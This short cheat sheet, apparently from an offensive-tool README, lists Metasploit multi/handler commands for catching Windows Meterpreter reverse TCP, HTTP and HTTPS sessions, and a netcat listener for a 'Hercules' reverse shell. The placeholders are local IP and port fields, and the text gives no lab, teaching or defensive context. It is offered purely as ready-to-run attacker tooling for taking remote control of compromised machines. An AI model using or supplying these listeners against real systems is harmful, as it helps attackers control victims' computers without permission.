#Meterpreter Reverse TCP

    msfconsole
    use exploit/multi/handler
    set payload windows/meterpreter/reverse_tcp
    set lport "Local Port Here"
    set lhost "Local Ip Here"
    run
#Meterpreter Reverse HTTP

    msfconsole
    use exploit/multi/handler
    set payload windows/meterpreter/reverse_http
    set lport "Local Port Here"
    set lhost "Local Ip Here"
    run
#Meterpreter Reverse HTTPS

    msfconsole
    use exploit/multi/handler
    set payload windows/meterpreter/reverse_https
    set lport "Local Port Here"
    set lhost "Local Ip Here"
    run
#HERCULES REVERSE SHELL

    nc -l -p "Local Port Here"


